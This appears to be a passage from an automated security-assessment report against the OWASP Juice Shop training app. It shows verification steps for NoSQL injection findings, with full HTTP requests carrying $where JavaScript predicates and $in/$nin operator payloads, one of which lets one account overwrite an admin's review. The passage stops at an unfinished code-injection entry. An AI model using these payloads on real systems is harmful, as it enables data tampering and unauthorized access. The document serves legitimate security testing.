**Attack · step 10** · `GET /rest/products/1%20%26%26%20%28569388%3D%3D%3D577177%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: id injected with a false JS predicate (569388===577177) empties the result
Verifier's observation: text absent: ""product""
⟦{"status":"success","data":[]}⟧: false predicate empties the review list
```

```http
GET /rest/products/1 && (569388===577177)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"status":"success","data":[]}⟧
```

**Control · step 11** · `GET /rest/products/1%20%26%26%20%28577177%21%3D%3D569388%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Independent true predicate (577177!==569388) again returns the full list
Verifier's observation: text present: ""product""
```

```http
GET /rest/products/1 && (577177!==569388)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw","liked":true},
```

**Control · step 12** · `GET /rest/products/1%20%26%26%20%28577177%21%3D%3D577177%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Independent false predicate (577177!==577177) again empties the result
Verifier's observation: text absent: ""product""
```

```http
GET /rest/products/1 && (577177!==577177)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Outcome · step 17** · `GET /rest/products/1%20%26%26%20%28577177%21%3D%3D577177%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Repeat run confirms the false predicate reliably suppresses all reviews
Verifier's observation: text absent: ""product""
```

```http
GET /rest/products/1 && (577177!==577177)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Normal request · step 13** (baseline input) · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
the selected text in the answer: yes
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op",⟦"product"⟧:1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"XwueECwKmmnkkqPvN","liked":true}]}
```

**Attack · step 14** (true condition) · `GET /rest/products/1%20%26%26%20%28569388%3D%3D%3D569388%29/reviews` as anonymous → 200, 395 bytes

```text
the selected text in the answer: yes
Compared with the false condition in step 15: same status 200; 12 of 13 JSON values differ, e.g. /data/0/message: absent → "One of my favorites!"; /data/0/author: absent → "admin@juice-sh.op".
```

```http
GET /rest/products/1%20%26%26%20%28569388%3D%3D%3D569388%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op",⟦"product"⟧:1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"XwueECwKmmnkkqPvN","liked":true}]}
```

**Attack · step 15** (false condition) · `GET /rest/products/1%20%26%26%20%28569388%3D%3D%3D577177%29/reviews` as anonymous → 200, 30 bytes

```text
the selected text in the answer: no
Compared with the normal request in step 8: same status 200; 12 of 13 JSON values differ, e.g. /data/0/message: "One of my favorites!" → absent; /data/0/author: "admin@juice-sh.op" → absent.
```

```http
GET /rest/products/1%20%26%26%20%28569388%3D%3D%3D577177%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 16** (true condition, second form) · `GET /rest/products/1%20%26%26%20%28577177%21%3D%3D569388%29/reviews` as anonymous → 200, 395 bytes

```text
the selected text in the answer: yes
Compared with the false condition, second form in step 17: same status 200; 12 of 13 JSON values differ, e.g. /data/0/message: absent → "One of my favorites!"; /data/0/author: absent → "admin@juice-sh.op".
```

```http
GET /rest/products/1%20%26%26%20%28577177%21%3D%3D569388%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op",⟦"product"⟧:1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"XwueECwKmmnkkqPvN","liked":true}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/:id/reviews` as code.
- **Test** — Recorded 12 HTTP responses, including responses to true and false conditions.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/:id/reviews
Template   1 && {{predicate}}
Responses  baseline 200, 395 B; crafted 500, 2552 B · 200, 395 B · 200, 30 B

the agent said: "id is concatenated directly (no quoting) into the $where JS expression 'this.product == ' + id, so a numeric-style boolean tail without quote-breaking should form valid JS and change which reviews are returned."
```

</details>

Cross-run key `routes/showproductreviews.ts|CWE-943` · files: `evidence/T-033-2daf02f0b4f0df7b-exchanges.json`, `evidence/T-033-2daf02f0b4f0df7b-poc.har`, `evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-…`, `evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-…`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | **🟠 High → 🔴 Critical** | CWE-943 · injection | [F-033](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-033) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.

Cross-run key `routes/showproductreviews.ts|CWE-943`

<a id="t-034"></a>
#### 🟨 T-034 · NoSQL JavaScript predicate built from order id — routes/trackOrder.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-943 · injection | clear | 2026-12-21 14:59 UTC | [F-034](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-034) |

**Why not confirmed:** No proof: the test ran, but the selected text is part of a sent value, so its presence may be an echo.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/order-history` | account-1 | 200, 30 bytes |
| 3 | `GET /rest/track-order/vrfb906d5c8test` | account-1 | 200, 59 bytes |
| **5** | `GET /rest/track-order/vrfb906d5c8test` | account-1 | 200, 59 bytes |
| **6** | `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28496570%3D%3D%3D496570%29%20%26%26%…` | account-1 | 200, 92 bytes |
| **7** | `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28496570%3D%3D%3D503463%29%20%26%26%…` | account-1 | 200, 92 bytes |
| **8** | `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28503463%21%3D%3D496570%29%20%26%26%…` | account-1 | 200, 92 bytes |
| **9** | `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28503463%21%3D%3D503463%29%20%26%26%…` | account-1 | 200, 92 bytes |
| **10** | `GET /rest/track-order/vrfb906d5c8test` | account-1 | 200, 59 bytes |
| **11** | `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28496570%3D%3D%3D496570%29%20%26%26%…` | account-1 | 200, 92 bytes |
| **12** | `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28496570%3D%3D%3D503463%29%20%26%26%…` | account-1 | 200, 92 bytes |
| **13** | `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28503463%21%3D%3D496570%29%20%26%26%…` | account-1 | 200, 92 bytes |
| **14** | `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28503463%21%3D%3D503463%29%20%26%26%…` | account-1 | 200, 92 bytes |
| **17** | `GET /rest/order-history` | admin-1 | 200, 594 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-034-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 5** (baseline input) · `GET /rest/track-order/vrfb906d5c8test` as account-1 → 200, 59 bytes

```text
the selected text in the answer: yes
```

```http
GET /rest/track-order/vrfb906d5c8test HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"⟦vrfb906d5c8test⟧"}]}
```

**Normal request · step 10** (baseline input) · `GET /rest/track-order/vrfb906d5c8test` as account-1 → 200, 59 bytes

```text
the selected text in the answer: yes
```

```http
GET /rest/track-order/vrfb906d5c8test HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"⟦vrfb906d5c8test⟧"}]}
```

**Attack · step 6** (true condition) · `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28496570%3D%3D%3D496570%29%20%26%26%…` as account-1 → 200, 92 bytes

```text
the selected text in the answer: yes
Compared with the false condition in step 7: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "vrfb906d5c8test' && (496570===503463) && 'x'=='x" → "vrfb906d5c8test' && (496570===496570) && 'x'=='x".
```

```http
GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28496570%3D%3D%3D496570%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"⟦vrfb906d5c8test⟧' && (496570===496570) && 'x'=='x"}]}
```

**Attack · step 7** (false condition) · `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28496570%3D%3D%3D503463%29%20%26%26%…` as account-1 → 200, 92 bytes

```text
the selected text in the answer: yes
Compared with the normal request in step 5: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "vrfb906d5c8test" → "vrfb906d5c8test' && (496570===503463) && 'x'=='x".
```

```http
GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28496570%3D%3D%3D503463%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"⟦vrfb906d5c8test⟧' && (496570===503463) && 'x'=='x"}]}
```

**Attack · step 8** (true condition, second form) · `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28503463%21%3D%3D496570%29%20%26%26%…` as account-1 → 200, 92 bytes

```text
the selected text in the answer: yes
Compared with the false condition, second form in step 9: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "vrfb906d5c8test' && (503463!==503463) && 'x'=='x" → "vrfb906d5c8test' && (503463!==496570) && 'x'=='x".
```

```http
GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28503463%21%3D%3D496570%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"⟦vrfb906d5c8test⟧' && (503463!==496570) && 'x'=='x"}]}
```

**Attack · step 9** (false condition, second form) · `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28503463%21%3D%3D503463%29%20%26%26%…` as account-1 → 200, 92 bytes

```text
the selected text in the answer: yes
Compared with the normal request in step 5: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "vrfb906d5c8test" → "vrfb906d5c8test' && (503463!==503463) && 'x'=='x".
```

```http
GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28503463%21%3D%3D503463%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"⟦vrfb906d5c8test⟧' && (503463!==503463) && 'x'=='x"}]}
```

**Attack · step 11** (true condition) · `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28496570%3D%3D%3D496570%29%20%26%26%…` as account-1 → 200, 92 bytes

```text
the selected text in the answer: yes
Compared with the false condition in step 12: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "vrfb906d5c8test' && (496570===503463) && 'x'=='x" → "vrfb906d5c8test' && (496570===496570) && 'x'=='x".
```

```http
GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28496570%3D%3D%3D496570%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"⟦vrfb906d5c8test⟧' && (496570===496570) && 'x'=='x"}]}
```

**Attack · step 12** (false condition) · `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28496570%3D%3D%3D503463%29%20%26%26%…` as account-1 → 200, 92 bytes

```text
the selected text in the answer: yes
Compared with the normal request in step 5: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "vrfb906d5c8test" → "vrfb906d5c8test' && (496570===503463) && 'x'=='x".
```

```http
GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28496570%3D%3D%3D503463%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"⟦vrfb906d5c8test⟧' && (496570===503463) && 'x'=='x"}]}
```

**Attack · step 13** (true condition, second form) · `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28503463%21%3D%3D496570%29%20%26%26%…` as account-1 → 200, 92 bytes

```text
the selected text in the answer: yes
Compared with the false condition, second form in step 14: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "vrfb906d5c8test' && (503463!==503463) && 'x'=='x" → "vrfb906d5c8test' && (503463!==496570) && 'x'=='x".
```

```http
GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28503463%21%3D%3D496570%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"⟦vrfb906d5c8test⟧' && (503463!==496570) && 'x'=='x"}]}
```

**Attack · step 14** (false condition, second form) · `GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28503463%21%3D%3D503463%29%20%26%26%…` as account-1 → 200, 92 bytes

```text
the selected text in the answer: yes
Compared with the normal request in step 5: same status 200; 1 of 2 JSON values differ, e.g. /data/0/orderId: "vrfb906d5c8test" → "vrfb906d5c8test' && (503463!==503463) && 'x'=='x".
```

```http
GET /rest/track-order/vrfb906d5c8test%27%20%26%26%20%28503463%21%3D%3D503463%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"⟦vrfb906d5c8test⟧' && (503463!==503463) && 'x'=='x"}]}
```

**Step 17** · `GET /rest/order-history` as admin-1 → 200, 594 bytes

```text
the selected text in the answer: no
```

```http
GET /rest/order-history HTTP/1.1
authorization: [identity admin-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"5267-54320750f4b75904","email":"*dm*n@j**c*-sh.*p","totalPrice":8.96,"bonus":0,"products":[{"quantity":3,"name":"Apple Juice (1000ml)","price":1.99,"total":5.97,"bonus":0},{"quantity":1,"name":"Orange Juice (1000ml)","price":2.99,"total":2.99,"bonus":0}],"eta":"4","delivered":false,"_id":"h8wDBgfHs34WfQG68"},{"orderId":"5267-1210b6eb31131bac","email":"*dm*n@j**c*-sh.*p","totalPrice":26.97,"bonus":3,"products":[{"quantity":3,"name":"Eggfruit Juice (500ml)","price":8.99,"total":26.97,"bonus":3}],"eta":"0","delivered":true,"_id":"Q4Y6jDF77ceH6qCcm"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 13 HTTP responses, including responses to true and false conditions.
- **Result** — the selected text is part of a sent value, so its presence may be an echo.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the selected text is part of a sent value, so its presence may be an echo.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   vrfb906d5c8test' && {{predicate}} && 'x'=='x
Responses  baseline 200, 59 B; crafted 200, 92 B

the agent said: "The :id param is concatenated unsanitized into a $where JS predicate; injecting a true/false sub-predicate will change whether any order record is returned."

experiment check: the selected text is part of a sent value, so its presence may be an echo
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-034-poc.har`, `evidence/T-034-nosql-javascript-predicate-built-from-order-id-http-1.png` · [test details](#details-t-034)

<a id="t-062"></a>
#### 🟨 T-062 · Review update lacks ownership check — routes/updateProductReviews.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-943 · injection | needs-attention | 2026-12-21 15:01 UTC | [F-062](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-062) |

**Why not confirmed:** No proof: the agent's confirmation failed the proof check: the selected text is part of a sent value, so its presence may be an echo.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 6 | `PATCH /rest/products/reviews` | account-1 | 500, 2673 bytes |
| 11 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 12 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 13 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 14 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 15 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 16 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 17 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 18 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 19 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 20 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 21 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| 22 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| 23 | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| … | 27 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-062-f8293d146db101eb-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 34** (baseline input) · `PATCH /rest/products/reviews` as account-1 → 200, 290 bytes

```http
PATCH /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"message":"vrf04b07986","id":⟦"rd8Y3S9yTHWkvATpw"}⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"modified":1,"original":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw"}],"updated":[{"message":"vrf04b07986","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw"}]}⟧
```

**Attack · step 36** (true condition) · `PATCH /rest/products/reviews` as account-1 → 200, 281 bytes

```text
Compared with the false condition in step 38: same status 200; 11 of 11 JSON values differ, e.g. /modified: 0 → 1; /original/0/message: absent → "vrf04b07986".
```

```http
PATCH /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"message":"vrf04b07986","id":⟦{⟧"$in":["⟦rd8Y3S9yTHWkvATpw⟧"⟦]⟧}}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"modified":1,"original":[{"message":"vrf04b07986","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw"}],"updated":[{"message":"vrf04b07986","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw"}]}⟧
```

**Attack · step 38** (false condition) · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Compared with the normal request in step 34: same status 200; 11 of 11 JSON values differ, e.g. /modified: 1 → 0; /original/0/message: "One of my favorites!" → absent.
```

```http
PATCH /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"message":"vrf04b07986","id":⟦{⟧"$in":["⟦vrf51a6cd191831051776915e8c3b22a1ab⟧"⟦]⟧}}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"modified":0,"original":[],"updated":[]}⟧
```

**Attack · step 40** (true condition, second form) · `PATCH /rest/products/reviews` as account-1 → 200, 281 bytes

```text
Compared with the false condition, second form in step 42: same status 200; 11 of 11 JSON values differ, e.g. /modified: 0 → 1; /original/0/message: absent → "vrf04b07986".
```

```http
PATCH /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"message":"vrf04b07986","id":⟦{⟧"$in":["⟦rd8Y3S9yTHWkvATpw⟧"⟦]⟧,"$nin":["vrf51a6cd191831051776915e8c3b22a1ab"]}}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"modified":1,"original":[{"message":"vrf04b07986","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw"}],"updated":[{"message":"vrf04b07986","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw"}]}⟧
```

**Attack · step 42** (false condition, second form) · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Compared with the normal request in step 34: same status 200; 11 of 11 JSON values differ, e.g. /modified: 1 → 0; /original/0/message: "One of my favorites!" → absent.
```

```http
PATCH /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"message":"vrf04b07986","id":⟦{⟧"$in":["⟦vrf51a6cd191831051776915e8c3b22a1ab⟧"⟦]⟧,"$nin":["rd8Y3S9yTHWkvATpw"]}}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"modified":0,"original":[],"updated":[]}⟧
```

**Attack · step 46** (true condition) · `PATCH /rest/products/reviews` as account-1 → 200, 281 bytes

```text
Compared with the false condition in step 48: same status 200; 11 of 11 JSON values differ, e.g. /modified: 0 → 1; /original/0/message: absent → "vrf04b07986".
```

```http
PATCH /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"message":"vrf04b07986","id":⟦{⟧"$in":["⟦rd8Y3S9yTHWkvATpw⟧"⟦]⟧}}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"modified":1,"original":[{"message":"vrf04b07986","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw"}],"updated":[{"message":"vrf04b07986","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw"}]}⟧
```

**Attack · step 48** (false condition) · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Compared with the normal request in step 34: same status 200; 11 of 11 JSON values differ, e.g. /modified: 1 → 0; /original/0/message: "One of my favorites!" → absent.
```

```http
PATCH /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"message":"vrf04b07986","id":⟦{⟧"$in":["⟦vrf51a6cd191831051776915e8c3b22a1ab⟧"⟦]⟧}}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"modified":0,"original":[],"updated":[]}⟧
```

**Attack · step 50** (true condition, second form) · `PATCH /rest/products/reviews` as account-1 → 200, 281 bytes

```text
Compared with the false condition, second form in step 52: same status 200; 11 of 11 JSON values differ, e.g. /modified: 0 → 1; /original/0/message: absent → "vrf04b07986".
```

```http
PATCH /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"message":"vrf04b07986","id":⟦{⟧"$in":["⟦rd8Y3S9yTHWkvATpw⟧"⟦]⟧,"$nin":["vrf51a6cd191831051776915e8c3b22a1ab"]}}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"modified":1,"original":[{"message":"vrf04b07986","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw"}],"updated":[{"message":"vrf04b07986","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"rd8Y3S9yTHWkvATpw"}]}⟧
```

**Attack · step 52** (false condition, second form) · `PATCH /rest/products/reviews` as account-1 → 200, 41 bytes

```text
Compared with the normal request in step 34: same status 200; 11 of 11 JSON values differ, e.g. /modified: 1 → 0; /original/0/message: "One of my favorites!" → absent.
```

```http
PATCH /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"message":"vrf04b07986","id":⟦{⟧"$in":["⟦vrf51a6cd191831051776915e8c3b22a1ab⟧"⟦]⟧,"$nin":["rd8Y3S9yTHWkvATpw"]}}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"modified":0,"original":[],"updated":[]}⟧
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 42 HTTP responses, including responses to true and false conditions. Request entries without a recorded response: 1.
- **Result** — the selected text is part of a sent value, so its presence may be an echo.
- **Verdict** — 🟡 **Undecided.** No proof: the agent's confirmation failed the proof check: the selected text is part of a sent value, so its presence may be an echo.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   PATCH /rest/products/reviews
Responses  baseline 200, 41 B · 200, 369 B · 200, 290 B · 200, 360 B · 200, 281 B; crafted 500 · 200, 41 B · 200, 369 B · 200, 281 B · 200, 360 B

the agent said: "A NoSQL operator object matching a real foreign review's _id (admin's review on product 1) lets account-1 overwrite it, unlike a non-matching literal id."

experiment check: the selected text is part of a sent value, so its presence may be an echo
```

</details>

Cross-run key `routes/updateproductreviews.ts|CWE-943` · files: `evidence/T-062-f8293d146db101eb-poc.har`, `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-1.png` · [test details](#details-t-062)

<a id="t-081"></a>
#### 🟨 T-081 · NoSQL operator injection — routes/likeProductReviews.ts:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟡 Medium, unchanged | CWE-943 · injection | needs-attention | 2026-12-21 15:04 UTC | [F-081](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-081) |

**Why not confirmed:** Agent stuck: it used the finding's three test plans without a proof. A new run may get further.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | account-1 | 200, 360 bytes |
| 5 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 6 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| 7 | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| 8 | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| 12 | `POST /rest/products/reviews` | account-1 | 200, 298 bytes |
| 13 | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |
| 16 | `POST /rest/products/reviews` | account-1 | 200, 476 bytes |
| 17 | `POST /rest/products/reviews` | account-1 | 403, 23 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 9 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — the controls stopped at step 17, where control 'true #1' was refused (HTTP 403).
- **Verdict** — 🟡 **Undecided.** Agent stuck: it used the finding's three test plans without a proof.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/products/reviews
Responses  baseline 200, 298 B · 200, 476 B; crafted 400 · 404 · 403, 23 B

the agent said: "req.body.id is passed unsanitized into findOne/update filters; sending {"$in":[...]} matches the targeted review the same as a plain id, proving operator injection is accepted as a query, using account-2 which has not yet liked this review."

experiment check: the controls stopped at step 17, where control 'true #1' was refused (HTTP 403)
```

</details>

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-081-poc.har` · [test details](#details-t-081)

### Code injection

<a id="t-008"></a>
#### 🟥 T-008 · Server-side eval of user profile username — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
